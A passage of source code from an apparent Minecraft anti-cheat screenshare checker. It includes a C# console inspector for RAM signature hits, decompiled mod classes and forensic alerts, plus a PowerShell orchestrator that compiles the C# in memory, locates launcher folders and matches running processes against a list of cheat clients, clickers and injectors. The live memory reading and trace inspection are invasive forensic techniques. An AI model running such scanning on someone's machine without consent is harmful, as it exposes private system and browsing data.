            Action<string, string> addL = delegate(string col, string txt)
            {
                string safe = (txt ?? "").Replace("\r", "").Replace("\t", "    ");
                lines.Add(new InspectorLine { Color = col, Text = safe, HlStart = -1, HlEnd = -1, HlColor = "" });
                cp.AppendLine(safe);
            };
            Action<string> addSec = delegate(string title)
            {
                if (lines.Count > 0) { addL(C_DIM, ""); }
                addL(C_DIM, "── " + title + " ──");
            };
            Action<string, string> addHlLine = delegate(string baseCol, string raw)
            {
                string safe = (raw ?? "").Replace("\r", "").Replace("\t", "    ");
                int a = safe.IndexOf("<<<");
                int b = a >= 0 ? safe.IndexOf(">>>", a + 3) : -1;
                if (a >= 0 && b > a)
                {
                    string before = safe.Substring(0, a).TrimEnd(' ');
                    string mid = safe.Substring(a + 3, b - (a + 3)).Trim();
                    string after = safe.Substring(b + 3).TrimStart(' ');
                    string sep1 = (before.Length > 0 && mid.Length > 0) ? " " : "";
                    string sep2 = (mid.Length > 0 && after.Length > 0) ? " " : "";
                    string clean = ">> " + before + sep1 + mid + sep2 + after;
                    int hs = 3 + before.Length + sep1.Length;
                    int he = hs + mid.Length;
                    lines.Add(new InspectorLine { Color = C_TEXT, Text = clean, HlStart = hs, HlEnd = he, HlColor = BOLD + accent });
                    cp.AppendLine(clean);
                }
                else
                {
                    string pref = (safe.StartsWith(">>") || safe.StartsWith("  ")) ? safe : ("   " + safe);
                    string c = pref.StartsWith(">>") ? (BOLD + C_WHITE) : baseCol;
                    lines.Add(new InspectorLine { Color = c, Text = pref, HlStart = -1, HlEnd = -1, HlColor = "" });
                    cp.AppendLine(pref);
                }
            };

            // Top summary header
            addL(BOLD + C_WHITE, string.Format("[{0}] {1}{2}", ur.Badge, ur.Text, string.IsNullOrEmpty(ur.Meta) ? "" : ("  (" + ur.Meta + ")")));

            if (ur.RamRef != null)
            {
                RamMatch rm = ur.RamRef;
                addL(C_MUTED, string.Format("сигнатура: {0}  ·  группа: {1}  ·  совпадений: {2}  ·  pid: {3}", rm.Pattern, rm.Group, rm.HitCount, rm.Pid));

                if (rm.Pid > 4 && rm.SampleAddrs != null && rm.SampleAddrs.Count > 0)
                {
                    addSec(string.Format("живая память вокруг 0x{0:X} (±1024 байт до и после)", rm.SampleAddrs[0]));
                    List<string> liveCtx = LiveMemoryScanner.ReadLiveContextAround(rm.Pid, rm.SampleAddrs[0], rm.Pattern, 1024);
                    if (liveCtx.Count > 0)
                    {
                        foreach (string ln in liveCtx)
                        {
                            bool isHit = ln.StartsWith(">>");
                            addL(isHit ? (BOLD + accent) : C_TEXT, ln);
                        }
                    }
                    else
                    {
                        addL(C_DIM, "процесс закрыт или страница памяти уже выгружена — смотри сохранённый дамп ниже");
                    }
                }

                List<string> srcSamples = (rm.WideSamples != null && rm.WideSamples.Count > 0) ? rm.WideSamples : rm.Samples;
                if (srcSamples != null && srcSamples.Count > 0)
                {
                    addSec(string.Format("сохранённые фрагменты памяти при скане ({0}, до и после совпадения)", srcSamples.Count));
                    for (int s = 0; s < srcSamples.Count; s++)
                    {
                        string[] parts = srcSamples[s].Split(new char[] { '\n' }, StringSplitOptions.RemoveEmptyEntries);
                        if (parts.Length > 0 && parts[0].StartsWith("[0x"))
                        {
                            addL(C_DIM, string.Format("#{0}  {1}", s + 1, parts[0]));
                            for (int pi = 1; pi < parts.Length; pi++)
                            {
                                string p = parts[pi].Trim();
                                if (p.Length == 0) continue;
                                addHlLine(C_MUTED, p);
                            }
                        }
                        else
                        {
                            addL(C_DIM, "#" + (s + 1));
                            for (int pi = 0; pi < parts.Length; pi++) addHlLine(C_MUTED, parts[pi].Trim());
                        }
                        if (s < srcSamples.Count - 1) addL(C_DIM, "");
                    }
                }
            }
            else if (ur.FindingRef != null && ur.ModRef != null)
            {
                ModReport m = ur.ModRef;
                Finding fn = ur.FindingRef;
                addL(C_MUTED, string.Format("мод: {0} ({1})", m.ModName, m.FileName));
                addL(C_DIM, "файл: " + m.FilePath);
                if (!string.IsNullOrEmpty(fn.Description)) addL(C_TEXT, "описание: " + fn.Description);

                if (fn.Evidence.Count > 0)
                {
                    addSec(string.Format("найденные улики ({0})", fn.Evidence.Count));
                    for (int i = 0; i < fn.Evidence.Count; i++)
                        addL(C_TEXT, string.Format("  [{0}] {1}", i + 1, fn.Evidence[i]));
                }

                // Disassemble up to 2 referenced classes directly from the .jar!
                HashSet<string> shownClasses = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                for (int i = 0; i < fn.Evidence.Count && shownClasses.Count < 2; i++)
                {
                    List<string> code = JarStaticAnalyzer.InspectClassInJar(m.FilePath, fn.Evidence[i]);
                    if (code.Count > 0 && shownClasses.Add(code[0]))
                    {
                        addSec("код класса из .jar");
                        foreach (string cl in code)
                        {
                            if (cl.StartsWith(">>")) addL(BOLD + accent, cl);
                            else if (cl.StartsWith("──")) addL(C_DIM, cl);
                            else if (cl.StartsWith("класс:") || cl.StartsWith("@Mixin")) addL(BOLD + C_WHITE, cl);
                            else if (cl.Contains("putfield ") || cl.TrimStart().StartsWith("@")) addL(C_AMBER, cl);
                            else if (cl.TrimStart().StartsWith("\"")) addL(C_MUTED, cl);
                            else addL(C_TEXT, cl);
                        }
                    }
                }
            }
            else if (ur.ModRef != null)
            {
                ModReport m = ur.ModRef;
                addL(C_MUTED, string.Format("вердикт: {0}  ·  загрузчик: {1}  ·  классов: {2}/{3}", m.VerdictLabel, m.Loader, m.ParsedClasses, m.TotalClasses));
                addL(C_DIM, "файл: " + m.FilePath);
                if (!string.IsNullOrEmpty(m.Sha256)) addL(C_DIM, "sha256: " + m.Sha256);
                if (!string.IsNullOrEmpty(m.DownloadSource)) addL(C_MUTED, "скачан с: " + m.DownloadSource);

                if (m.Findings.Count > 0)
                {
                    addSec(string.Format("все признаки в моде ({0})", m.Findings.Count));
                    string firstEvidence = "";
                    for (int i = 0; i < m.Findings.Count; i++)
                    {
                        Finding fn = m.Findings[i];
                        addL(SeverityToColor(fn.Severity), string.Format("[{0}] {1}", fn.Category, fn.Title));
                        if (!string.IsNullOrEmpty(fn.Description)) addL(C_MUTED, "    " + fn.Description);
                        foreach (string ev in fn.Evidence)
                        {
                            addL(C_TEXT, "    · " + ev);
                            if (string.IsNullOrEmpty(firstEvidence)) firstEvidence = ev;
                        }
                    }
                    if (!string.IsNullOrEmpty(firstEvidence))
                    {
                        List<string> code = JarStaticAnalyzer.InspectClassInJar(m.FilePath, firstEvidence);
                        if (code.Count > 0)
                        {
                            addSec("код первого задетекченного класса (.class)");
                            foreach (string cl in code)
                            {
                                if (cl.StartsWith(">>")) addL(BOLD + accent, cl);
                                else if (cl.StartsWith("──")) addL(C_DIM, cl);
                                else if (cl.StartsWith("класс:") || cl.StartsWith("@Mixin")) addL(BOLD + C_WHITE, cl);
                                else if (cl.Contains("putfield ") || cl.TrimStart().StartsWith("@")) addL(C_AMBER, cl);
                                else if (cl.TrimStart().StartsWith("\"")) addL(C_MUTED, cl);
                                else addL(C_TEXT, cl);
                            }
                        }
                    }
                }
            }
            else if (ur.AlertRefs != null && ur.AlertRefs.Count > 0)
            {
                if (ur.AlertRefs.Count > 1)
                    addL(C_MUTED, string.Format("сгруппировано записей: {0}", ur.AlertRefs.Count));

                int lim = Math.Min(ur.AlertRefs.Count, 40);
                int diskReads = 0;
                for (int i = 0; i < lim; i++)
                {
                    ForensicAlert a = ur.AlertRefs[i];
                    string ts = string.IsNullOrEmpty(a.Timestamp) ? "" : (" · " + a.Timestamp);
                    if (ur.AlertRefs.Count > 1)
                        addSec(string.Format("#{0}  {1}{2}", i + 1, a.Source ?? "win", ts));
                    else if (!string.IsNullOrEmpty(a.Timestamp))
                        addL(C_DIM, string.Format("источник: {0}  ·  время: {1}", a.Source ?? "win", a.Timestamp));

                    if (!string.IsNullOrEmpty(a.Title)) addL(SeverityToColor(a.Severity), a.Title);
                    if (!string.IsNullOrEmpty(a.Path)) addL(C_MUTED, "путь: " + a.Path);
                    if (!string.IsNullOrEmpty(a.Detail)) addL(C_TEXT, "детали: " + a.Detail);

                    if (a.ContextLines != null && a.ContextLines.Count > 0)
                    {
                        addSec("контекст строк файла (до и после совпадения)");
                        foreach (string cl in a.ContextLines)
                        {
                            bool isHit = cl.StartsWith(">>");
                            addL(isHit ? (BOLD + accent) : C_TEXT, cl);
                        }
                    }
                    else if (!string.IsNullOrEmpty(a.Path) && diskReads < 3)
                    {
                        List<string> fileCtx = ReadTextFileContext(a.Path, (a.Detail ?? "") + " | " + (a.Title ?? ""), 12);
                        if (fileCtx.Count > 0)
                        {
                            diskReads++;
                            addSec("фрагмент файла на диске (±12 строк)");
                            foreach (string fl in fileCtx)
                            {
                                bool isHit = fl.StartsWith(">>");
                                addL(isHit ? (BOLD + accent) : C_TEXT, fl);
                            }
                        }
                    }
                }
                if (ur.AlertRefs.Count > lim)
                    addL(C_DIM, string.Format("… и ещё {0} записей в этой группе", ur.AlertRefs.Count - lim));
            }
            else
            {
                if (!string.IsNullOrEmpty(ur.Detail))
                {
                    addSec("полная информация");
                    addL(C_TEXT, ur.Detail);
                    List<string> fileCtx = ReadTextFileContext(ur.Detail.Trim(), ur.Text, 12);
                    if (fileCtx.Count > 0)
                    {
                        addSec("фрагмент файла (±12 строк)");
                        foreach (string fl in fileCtx)
                            addL(fl.StartsWith(">>") ? (BOLD + accent) : C_TEXT, fl);
                    }
                }
                else
                {
                    addL(C_DIM, "дополнительного контекста для этой строки нет");
                }
            }

            plainCopy = cp.ToString();
            return lines;
        }

        private static List<InspectorLine> WrapInspectorLines(List<InspectorLine> raw, int width)
        {
            List<InspectorLine> wrapped = new List<InspectorLine>();
            if (width < 12) width = 12;
            foreach (InspectorLine ln in raw)
            {
                string t = ln.Text ?? "";
                if (t.Length <= width)
                {
                    wrapped.Add(ln);
                    continue;
                }
                int pos = 0;
                while (pos < t.Length)
                {
                    int take = Math.Min(width, t.Length - pos);
                    string chunk = t.Substring(pos, take);
                    int hs = -1, he = -1;
                    if (ln.HlStart >= 0 && ln.HlEnd > ln.HlStart)
                    {
                        int interStart = Math.Max(pos, ln.HlStart);
                        int interEnd = Math.Min(pos + take, ln.HlEnd);
                        if (interEnd > interStart)
                        {
                            hs = interStart - pos;
                            he = interEnd - pos;
                        }
                    }
                    wrapped.Add(new InspectorLine { Text = chunk, Color = ln.Color, HlStart = hs, HlEnd = he, HlColor = ln.HlColor });
                    pos += take;
                }
            }
            return wrapped;
        }

        private static bool ShowRowInspector(UiRow ur, IntPtr hIn, bool openedByMouse)
        {
            string plainCopy;
            List<InspectorLine> rawLines = BuildInspectorContent(ur, out plainCopy);
            int scroll = 0;
            string hoverId = "";
            string notice = "";
            bool prevLeft = openedByMouse;
            bool needRedraw = true;
            List<HitBox> boxes = new List<HitBox>();
            List<InspectorLine> wrapped = new List<InspectorLine>();
            int lastWrapW = -1;
            int pageSize = 15;

            while (true)
            {
                if (needRedraw)
                {
                    needRedraw = false;
                    int w = SafeWidth();
                    int h = SafeHeight();
                    int colW = Math.Min(98, Math.Max(60, w - 6));
                    int pad = Math.Max(0, (w - colW) / 2);
                    int contentW = colW - 2;
                    pageSize = Math.Max(5, h - 6);

                    if (contentW != lastWrapW)
                    {
                        wrapped = WrapInspectorLines(rawLines, contentW);
                        lastWrapW = contentW;
                    }
                    int maxScroll = Math.Max(0, wrapped.Count - pageSize);
                    if (scroll > maxScroll) scroll = maxScroll;
                    if (scroll < 0) scroll = 0;

                    boxes = new List<HitBox>();
                    StringBuilder sb = new StringBuilder(6144);
                    sb.Append("\x1b[?25l\x1b[H");
                    int curRow = 0;
                    sb.Append("\x1b[K\n"); curRow++;

                    // Header: clickable "← назад" + severity bar + badge + title
                    string backTxt = "← назад";
                    boxes.Add(new HitBox { Row = curRow, X1 = pad, X2 = pad + backTxt.Length - 1, Id = "act:back" });
                    bool hasBar = (ur.Color == C_RED || ur.Color == C_AMBER || ur.Color == C_GREEN);
                    string badgeTxt = ur.Badge ?? "";
                    int titleMax = Math.Max(10, colW - backTxt.Length - 3 - (hasBar ? 2 : 0) - badgeTxt.Length - 2);
                    string titleFit = Fit(ur.Text, titleMax);

                    sb.Append(' ', pad)
                      .Append(Col(hoverId == "act:back" ? (BOLD + C_WHITE) : C_MUTED, backTxt))
                      .Append("   ");
                    if (hasBar) sb.Append(Col(ur.Color, "▎ "));
                    sb.Append(Col(ur.Color, badgeTxt)).Append("  ").Append(Col(BOLD + C_WHITE, titleFit)).Append("\x1b[K\n");
                    curRow++;

                    // Hairline separator
                    sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append("\x1b[K\n"); curRow++;

                    // Scrollbar geometry
                    int thumbPos = 0, thumbLen = pageSize;
                    if (wrapped.Count > pageSize)
                    {
                        thumbLen = Math.Max(1, (pageSize * pageSize) / wrapped.Count);
                        thumbPos = (scroll * (pageSize - thumbLen)) / Math.Max(1, wrapped.Count - pageSize);
                    }

                    // Inspector viewport lines
                    for (int k = 0; k < pageSize; k++)
                    {
                        int idx = scroll + k;
                        string scrollChar = (wrapped.Count <= pageSize) ? " " : ((k >= thumbPos && k < thumbPos + thumbLen) ? Col(C_MUTED, "┃") : Col(C_LINE, "│"));
                        sb.Append(' ', pad);
                        if (idx < wrapped.Count)
                        {
                            InspectorLine ln = wrapped[idx];
                            string txt = ln.Text ?? "";
                            int padR = Math.Max(0, contentW - txt.Length);
                            if (ln.HlStart >= 0 && ln.HlEnd > ln.HlStart && ln.HlEnd <= txt.Length)
                            {
                                if (ln.HlStart > 0) sb.Append(ln.Color).Append(txt.Substring(0, ln.HlStart)).Append(RST);
                                sb.Append(ln.HlColor).Append(txt.Substring(ln.HlStart, ln.HlEnd - ln.HlStart)).Append(RST);
                                if (ln.HlEnd < txt.Length) sb.Append(ln.Color).Append(txt.Substring(ln.HlEnd)).Append(RST);
                            }
                            else
                            {
                                sb.Append(ln.Color).Append(txt).Append(RST);
                            }
                            if (padR > 0) sb.Append(' ', padR);
                            sb.Append(" ").Append(scrollChar).Append("\x1b[K\n");
                        }
                        else
                        {
                            sb.Append(' ', contentW + 1).Append(scrollChar).Append("\x1b[K\n");
                        }
                        curRow++;
                    }

                    // Bottom hairline separator
                    sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append("\x1b[K\n"); curRow++;

                    // Footer: position / notice left, controls right
                    int footRow = curRow;
                    string leftStr = !string.IsNullOrEmpty(notice)
                        ? notice
                        : string.Format("строки {0}–{1} из {2}", wrapped.Count == 0 ? 0 : (scroll + 1), Math.Min(wrapped.Count, scroll + pageSize), wrapped.Count);
                    string bNav = "[↑↓] прокрутка";
                    string bCopy = "[c] копия";
                    string bBack = "[esc] назад";
                    int rightW = bNav.Length + 2 + bCopy.Length + 2 + bBack.Length;
                    bool hideNav = (leftStr.Length + rightW + 2 > colW);
                    if (hideNav) rightW = bCopy.Length + 2 + bBack.Length;
                    int fGap = Math.Max(1, colW - leftStr.Length - rightW);

                    sb.Append(' ', pad).Append(Col(!string.IsNullOrEmpty(notice) ? C_GREEN : C_DIM, leftStr)).Append(' ', fGap);
                    int cx = pad + leftStr.Length + fGap;
                    if (!hideNav)
                    {
                        sb.Append(Col(C_DIM, bNav)).Append("  ");
                        cx += bNav.Length + 2;
                    }
                    boxes.Add(new HitBox { Row = footRow, X1 = cx, X2 = cx + bCopy.Length - 1, Id = "act:copy" });
                    sb.Append(Col(hoverId == "act:copy" ? C_WHITE : C_MUTED, bCopy)).Append("  ");
                    cx += bCopy.Length + 2;

                    boxes.Add(new HitBox { Row = footRow, X1 = cx, X2 = cx + bBack.Length - 1, Id = "act:back" });
                    sb.Append(Col(hoverId == "act:back" ? C_WHITE : C_MUTED, bBack));
                    sb.Append("\x1b[K\x1b[J");

                    Console.Write(sb.ToString());
                    notice = "";
                }

                INPUT_RECORD[] recs = new INPUT_RECORD[1];
                uint readCount;
                if (!ReadConsoleInput(hIn, recs, 1, out readCount) || readCount == 0) continue;
                INPUT_RECORD rec = recs[0];

                if (rec.EventType == 0x0004) { needRedraw = true; continue; }

                if (rec.EventType == 0x0001 && rec.KeyEvent.bKeyDown != 0)
                {
                    ushort vk = rec.KeyEvent.wVirtualKeyCode;
                    char ch = char.ToLowerInvariant(rec.KeyEvent.UnicodeChar);
                    if (vk == 27 || vk == 8 || ch == 'q') return false;
                    if (ch == 'c')
                    {
                        notice = CopyTextToClipboard(plainCopy) ? "контекст скопирован в буфер обмена" : "не удалось скопировать";
                        needRedraw = true;
                        continue;
                    }
                    int maxS = Math.Max(0, wrapped.Count - pageSize);
                    if (vk == 38 && scroll > 0) { scroll--; needRedraw = true; continue; }
                    if (vk == 40 && scroll < maxS) { scroll++; needRedraw = true; continue; }
                    if (vk == 33 && scroll > 0) { scroll = Math.Max(0, scroll - Math.Max(1, pageSize - 2)); needRedraw = true; continue; }
                    if (vk == 34 && scroll < maxS) { scroll = Math.Min(maxS, scroll + Math.Max(1, pageSize - 2)); needRedraw = true; continue; }
                    if (vk == 36 && scroll > 0) { scroll = 0; needRedraw = true; continue; }
                    if (vk == 35 && scroll < maxS) { scroll = maxS; needRedraw = true; continue; }
                }
                else if (rec.EventType == 0x0002)
                {
                    if (rec.MouseEvent.dwEventFlags == 0x0004)
                    {
                        short delta = (short)((rec.MouseEvent.dwButtonState >> 16) & 0xFFFF);
                        int maxS = Math.Max(0, wrapped.Count - pageSize);
                        int oldS = scroll;
                        if (delta > 0) scroll = Math.Max(0, scroll - 4);
                        else if (delta < 0) scroll = Math.Min(maxS, scroll + 4);
                        if (scroll != oldS) needRedraw = true;
                        continue;
                    }

                    int mx = rec.MouseEvent.dwMousePosition.X;
                    int my = rec.MouseEvent.dwMousePosition.Y;
                    string newHover = "";
                    for (int i = 0; i < boxes.Count; i++)
                    {
                        if (my == boxes[i].Row && mx >= boxes[i].X1 && mx <= boxes[i].X2) { newHover = boxes[i].Id; break; }
                    }
                    if (newHover != hoverId) { hoverId = newHover; needRedraw = true; }

                    bool leftNow = (rec.MouseEvent.dwButtonState & 0x0001) != 0;
                    if (leftNow && !prevLeft && rec.MouseEvent.dwEventFlags == 0 && !string.IsNullOrEmpty(newHover))
                    {
                        if (newHover == "act:back") return true;
                        if (newHover == "act:copy")
                        {
                            notice = CopyTextToClipboard(plainCopy) ? "контекст скопирован в буфер обмена" : "не удалось скопировать";
                            needRedraw = true;
                        }
                    }
                    prevLeft = leftNow;
                }
            }
        }

        private static bool CopyTextToClipboard(string text)
        {
            try
            {
                if (!OpenClipboard(IntPtr.Zero)) return false;
                try
                {
                    EmptyClipboard();
                    IntPtr hGlobal = Marshal.StringToHGlobalUni(text ?? "");
                    if (SetClipboardData(13, hGlobal) == IntPtr.Zero)
                    {
                        Marshal.FreeHGlobal(hGlobal);
                        return false;
                    }
                    return true;
                }
                finally
                {
                    CloseClipboard();
                }
            }
            catch { return false; }
        }

        private static bool CopySummaryToClipboard(FullSsReport r)
        {
            try
            {
                StringBuilder sb = new StringBuilder();
                sb.AppendLine(string.Format("enjoy ss ({0}) | {1}@{2}", r.GeneratedAt, r.UserName, r.ComputerName));
                sb.AppendLine(string.Format("вердикт: {0} | крит: {1} | моды: {2}/{3} | очистка: {4}%",
                    r.OverallVerdict, r.TotalHighAlerts, r.ForbiddenMods, r.TotalMods, r.CleaningScore));
                foreach (ProcessScanResult p in r.LiveProcesses)
                {
                    if (p.RamMatches.Count > 0 || p.SuspiciousDlls.Count > 0 || p.UnbackedPeCount > 0)
                    {
                        sb.AppendLine(string.Format("\n[RAM {0} PID={1}] {2} МБ:", p.ProcessName, p.Pid, p.ScannedMb));
                        for (int i = 0; i < Math.Min(25, p.RamMatches.Count); i++)
                            sb.AppendLine(string.Format("  - [{0}] {1} (x{2})", p.RamMatches[i].Group, p.RamMatches[i].Label, p.RamMatches[i].HitCount));
                        foreach (string d in p.SuspiciousDlls) sb.AppendLine("  - [DLL] " + d);
                    }
                }
                foreach (ModReport m in r.Mods)
                {
                    if (m.Verdict == "clean") continue;
                    sb.AppendLine(string.Format("\n[{0}] {1} ({2}):", m.VerdictLabel, m.ModName, m.FileName));
                    for (int i = 0; i < Math.Min(20, m.Findings.Count); i++)
                        sb.AppendLine("  - " + m.Findings[i].Title);
                }
                foreach (ForensicAlert a in r.WindowsTraceAlerts)
                    if (a.Severity == "high") sb.AppendLine("[WIN] " + a.Title + " | " + a.Path);
                foreach (ForensicAlert a in r.BrowserDnsAlerts)
                    if (a.Severity == "high") sb.AppendLine("[NET] " + a.Title + " | " + a.Path);
                foreach (ForensicAlert a in r.AntiSsAlerts)
                    if (a.Severity == "high") sb.AppendLine("[ANTI-SS] " + a.Title);

                return CopyTextToClipboard(sb.ToString());
            }
            catch { return false; }
        }
    }
}
'@

# Compile embedded C# 5.0 engine in memory
Add-Type -TypeDefinition $csharpCode -ReferencedAssemblies @(
    "System.IO.Compression",
    "System.IO.Compression.FileSystem",
    "System.Web.Extensions",
    "System.Core"
)

# ============================================================================
#  PowerShell Orchestrator: Live Process / Anti-SS / Auto-Discovery / Menu
# ============================================================================
function Test-IsAdmin {
    try {
        $id = [Security.Principal.WindowsIdentity]::GetCurrent()
        $p = New-Object Security.Principal.WindowsPrincipal($id)
        return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    } catch { return $false }
}

function Parse-RawArgs {
    $result = New-Object System.Collections.Generic.List[string]
    for ($i = 1; $i -le 9; $i++) {
        $v = [Environment]::GetEnvironmentVariable("MC_ARG$i")
        if (-not [string]::IsNullOrWhiteSpace($v)) { $result.Add($v) }
    }
    if ($result.Count -eq 0 -and -not [string]::IsNullOrWhiteSpace($env:MC_RAW_ARGS)) {
        $ms = [regex]::Matches($env:MC_RAW_ARGS, '("([^"]+)"|(\S+))')
        foreach ($m in $ms) {
            $val = if ($m.Groups[2].Success) { $m.Groups[2].Value } else { $m.Groups[3].Value }
            if (-not [string]::IsNullOrWhiteSpace($val)) { $result.Add($val) }
        }
    }
    return $result
}

function Find-GameDirs {
    param([System.Collections.Generic.List[string]]$ExtraDirs)
    $dirs = New-Object System.Collections.Generic.List[string]
    $seen = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)

    $addDir = {
        param($p)
        if (-not [string]::IsNullOrWhiteSpace($p) -and (Test-Path -LiteralPath $p -PathType Container)) {
            $full = [System.IO.Path]::GetFullPath($p)
            if ($seen.Add($full)) { $dirs.Add($full) }
        }
    }

    if ($ExtraDirs -ne $null) {
        foreach ($e in $ExtraDirs) { & $addDir $e }
    }

    $appdata = $env:APPDATA
    $user = $env:USERPROFILE
    & $addDir (Join-Path $appdata ".minecraft")
    & $addDir (Join-Path $appdata ".tlauncher\legacy\Minecraft\game")
    & $addDir (Join-Path $appdata "LegacyLauncher")
    & $addDir (Join-Path $user ".lunarclient\offline\multiver")

    $globs = @(
        (Join-Path $appdata "ModrinthApp\profiles\*"),
        (Join-Path $appdata "com.modrinth.theseus\profiles\*"),
        (Join-Path $appdata "PrismLauncher\instances\*\.minecraft"),
        (Join-Path $appdata "PrismLauncher\instances\*\minecraft"),
        (Join-Path $user "curseforge\minecraft\Instances\*")
    )
    foreach ($g in $globs) {
        try {
            Get-ChildItem -Path $g -Directory -ErrorAction SilentlyContinue | ForEach-Object { & $addDir $_.FullName }
        } catch {}
    }
    return $dirs
}

function Find-ModsFoldersFromGameDirs {
    param([System.Collections.Generic.List[string]]$GameDirs)
    $mods = New-Object System.Collections.Generic.List[string]
    $seen = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($gd in $GameDirs) {
        $m = Join-Path $gd "mods"
        if (Test-Path -LiteralPath $m -PathType Container) {
            $full = [System.IO.Path]::GetFullPath($m)
            if ($seen.Add($full)) { $mods.Add($full) }
        }
        $vGlob = Join-Path $gd "versions\*\mods"
        try {
            Get-ChildItem -Path $vGlob -Directory -ErrorAction SilentlyContinue | ForEach-Object {
                $full = [System.IO.Path]::GetFullPath($_.FullName)
                if ($seen.Add($full)) { $mods.Add($full) }
            }
        } catch {}
    }
    return $mods
}

function Invoke-LiveProcessAndRamScan {
    param(
        [McSsChecker.FullSsReport]$Report,
        [int]$ForcePid = 0,
        [bool]$Silent = $false,
        [bool]$IsAdmin = $false
    )
    $procs = @()
    try {
        $procs = @(Get-CimInstance Win32_Process -ErrorAction Stop)
    } catch {
        try { $procs = @(Get-WmiObject Win32_Process -ErrorAction SilentlyContinue) } catch {}
    }

    $suspToolPatterns = @(
        @{ pat = "systemloader"; label = "Запущен чит-лоадер System Loader (SystemDLC)"; sev = "high" },
        @{ pat = "system loader"; label = "Запущен чит-лоадер System Loader (SystemDLC)"; sev = "high" },
        @{ pat = "system_loader"; label = "Запущен чит-лоадер System Loader (SystemDLC)"; sev = "high" },
        @{ pat = "sysloader"; label = "Запущен чит-лоадер System Loader (SystemDLC)"; sev = "high" },
        @{ pat = "systemclient"; label = "Запущен процесс чита SystemClient"; sev = "high" },
        @{ pat = "opautoclicker"; label = "Запущен кликер OP Auto Clicker"; sev = "high" },
        @{ pat = "gsautoclicker"; label = "Запущен кликер GS Auto Clicker"; sev = "high" },
        @{ pat = "autoclicker"; label = "Запущен автокликер"; sev = "high" },
        @{ pat = "tinytask"; label = "Запущен макрос TinyTask"; sev = "high" },
        @{ pat = "autohotkey"; label = "Запущен AutoHotkey (макросы)"; sev = "medium" },
        @{ pat = "xmousebutton"; label = "Запущен X-Mouse Button Control"; sev = "medium" },
        @{ pat = "cheatengine"; label = "Запущен Cheat Engine"; sev = "high" },
        @{ pat = "extremeinjector"; label = "Запущен инжектор Extreme Injector"; sev = "high" },
        @{ pat = "xenos"; label = "Запущен DLL-инжектор Xenos"; sev = "high" },
        @{ pat = "processhacker"; label = "Запущен Process Hacker"; sev = "medium" },
        @{ pat = "systeminformer"; label = "Запущен System Informer"; sev = "medium" },
        @{ pat = "vape"; label = "Запущен процесс чита Vape"; sev = "high" },
        @{ pat = "slinky"; label = "Запущен процесс чита Slinky"; sev = "high" },
        @{ pat = "doomsday"; label = "Запущен процесс чита Doomsday"; sev = "high" },
        @{ pat = "driplite"; label = "Запущен процесс чита Drip Lite"; sev = "high" },
        @{ pat = "nursultan"; label = "Запущен процесс чита Nursultan"; sev = "high" },
        @{ pat = "celestial"; label = "Запущен процесс чита Celestial"; sev = "high" },
        @{ pat = "expensive"; label = "Запущен процесс чита Expensive"; sev = "high" },
        @{ pat = "wexside"; label = "Запущен процесс чита Wexside"; sev = "high" },
        @{ pat = "akrien"; label = "Запущен процесс чита Akrien"; sev = "high" },
        @{ pat = "catlean"; label = "Запущен процесс чита Catlean"; sev = "high" },
        @{ pat = "rockstar"; label = "Запущен процесс чита RockStar"; sev = "high" },
        @{ pat = "systemdlc"; label = "Запущен процесс чита SystemDLC"; sev = "high" },
        @{ pat = "nightdlc"; label = "Запущен процесс чита NightDLC"; sev = "high" },
        @{ pat = "nightlydlc"; label = "Запущен процесс чита NightlyDLC"; sev = "high" },
        @{ pat = "spectadlc"; label = "Запущен процесс чита SpectaDLC"; sev = "high" },
        @{ pat = "divinedlc"; label = "Запущен процесс чита DivineDLC"; sev = "high" },
        @{ pat = "zenith"; label = "Запущен процесс чита Zenith"; sev = "high" },
        @{ pat = "catlavan"; label = "Запущен процесс чита Catlavan"; sev = "high" },
        @{ pat = "evaware"; label = "Запущен процесс чита EvaWare"; sev = "high" },
        @{ pat = "monoton"; label = "Запущен процесс чита Monoton"; sev = "high" },
        @{ pat = "deadcode"; label = "Запущен процесс чита DeadCode"; sev = "high" },
        @{ pat = "minced"; label = "Запущен процесс чита Minced"; sev = "high" },
        @{ pat = "haruka"; label = "Запущен процесс чита Haruka"; sev = "high" },
        @{ pat = "fluger"; label = "Запущен процесс чита Fluger"; sev = "high" },
        @{ pat = "relake"; label = "Запущен процесс чита Relake"; sev = "high" },
        @{ pat = "troxill"; label = "Запущен процесс чита Troxill"; sev = "high" },
        @{ pat = "dettex"; label = "Запущен процесс чита Dettex"; sev = "high" },
        @{ pat = "speedautoclicker"; label = "Запущен кликер SpeedAutoClicker"; sev = "high" },
        @{ pat = "mantisclicker"; label = "Запущен кликер Mantis"; sev = "high" },
        @{ pat = "glockclicker"; label = "Запущен кликер GlockClicker"; sev = "high" },
        @{ pat = "bloody7"; label = "Запущено ПО макросов Bloody7"; sev = "medium" },
        @{ pat = "keydominator"; label = "Запущено ПО макросов KeyDominator"; sev = "medium" }
    )

    $mcCandidates = New-Object System.Collections.Generic.List[object]
    $pyCandidates = New-Object System.Collections.Generic.List[object]
    $ahkCandidates = New-Object System.Collections.Generic.List[object]
    $nodeCandidates = New-Object System.Collections.Generic.List[object]
    $consoleCandidates = New-Object System.Collections.Generic.List[object]
    $explorerPids = New-Object System.Collections.Generic.List[int]
    $procByPid = @{}
    foreach ($p in $procs) { $procByPid[[int]$p.ProcessId] = $p }

    # Build self process tree (ourselves + parent cmd/conhost/terminal) so console RAM scan never self-triggers!
    $selfTreePids = New-Object 'System.Collections.Generic.HashSet[int]'
    $curSelf = $PID
    for ($hop = 0; $hop -lt 8; $hop++) {
        [void]$selfTreePids.Add($curSelf)
        if (-not $procByPid.ContainsKey($curSelf)) { break }
        $pp = [int]$procByPid[$curSelf].ParentProcessId
        if ($pp -le 4 -or -not $procByPid.ContainsKey($pp)) { break }
        $pName = ([string]$procByPid[$pp].Name).ToLowerInvariant()
        if ($pName -eq "explorer.exe" -or $pName -eq "services.exe" -or $pName -eq "wininit.exe") { break }
        $curSelf = $pp
    }
    foreach ($p in $procs) {
        $pp = [int]$p.ParentProcessId
        if ($selfTreePids.Contains($pp)) {
            $ln = ([string]$p.Name).ToLowerInvariant()
